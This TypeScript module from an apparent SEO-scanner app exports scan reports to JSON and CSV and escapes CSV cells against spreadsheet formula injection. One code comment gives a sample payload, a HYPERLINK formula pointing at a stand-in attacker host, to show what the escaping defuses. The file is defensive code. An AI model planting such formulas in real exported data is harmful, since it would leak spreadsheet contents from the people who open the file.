import type { BatchScanItem, SeoReport } from '../types/seo';
import { safeHost } from './history';

function download(filename: string, contents: string, mime: string): void {
  const blob = new Blob([contents], { type: `${mime};charset=utf-8` });
  const url = URL.createObjectURL(blob);
  const link = document.createElement('a');
  link.href = url;
  link.download = filename;
  document.body.appendChild(link);
  link.click();
  document.body.removeChild(link);
  URL.revokeObjectURL(url);
}

/**
 * Quote a CSV field and defuse spreadsheet formula injection.
 *
 * Report text is taken from the scanned page, so a title of
 * =HYPERLINK("https://evil.example?d="&A2,"Open") would otherwise execute when
 * the analyst opens the file. Excel, LibreOffice, and Sheets all treat a
 * leading = + - @ TAB or CR as the start of a formula, so those get a leading
 * apostrophe, which spreadsheets strip on display.
 */
export function csvCell(value: unknown): string {
  const text = value === undefined || value === null ? '' : String(value);
  const dangerous = /^[=+\-@\t\r]/.test(text);
  const escaped = (dangerous ? `'${text}` : text).replace(/"/g, '""');
  return `"${escaped}"`;
}

function toCsv(rows: unknown[][]): string {
  return rows.map((row) => row.map(csvCell).join(',')).join('\r\n');
}

/** Windows and most spreadsheets need a BOM to read UTF-8 correctly. */
function withBom(csv: string): string {
  return `\uFEFF${csv}`;
}

function stamp(url: string): string {
  return `${safeHost(url)}-${new Date().toISOString().slice(0, 10)}`;
}

export function exportReportJson(report: SeoReport): void {
  download(
    `seo-report-${stamp(report.finalUrl)}.json`,
    JSON.stringify(report, null, 2),
    'application/json'
  );
}

export function exportReportCsv(report: SeoReport): void {
  const rows: unknown[][] = [
    ['URL', report.finalUrl],
    ['Scanned at', report.scannedAt],
    ['Score', report.score],
    ['Rating', report.rating.label],
    [],
    ['Category', 'Check', 'Status', 'Weight', 'Message', 'Value', 'How to fix'],
    ...report.checks.map((check) => [
      check.category,
      check.label,
      check.status,
      check.weight,
      check.message,
      check.value ?? '',
      check.status === 'pass' || check.status === 'info' ? '' : check.fix,
    ]),
  ];
  download(`seo-report-${stamp(report.finalUrl)}.csv`, withBom(toCsv(rows)), 'text/csv');
}

export function exportBatchCsv(items: BatchScanItem[]): void {
  const rows: unknown[][] = [
    ['URL', 'Status', 'Score', 'Rating', 'Failed', 'Warnings', 'Top issue', 'Response (ms)'],
    ...items.map((item) => {
      if (!item.ok || !item.report)
        return [item.url, 'error', '', '', '', '', item.error ?? '', ''];
      const top = item.report.recommendations[0];
      return [
        item.report.finalUrl,
        'scanned',
        item.report.score,
        item.report.rating.label,
        item.report.summary.failed,
        item.report.summary.warnings,
        top ? top.label : 'No issues found',
        item.report.details.loadTimeMs,
      ];
    }),
  ];
  download(
    `seo-batch-${new Date().toISOString().slice(0, 10)}.csv`,
    withBom(toCsv(rows)),
    'text/csv'
  );
}
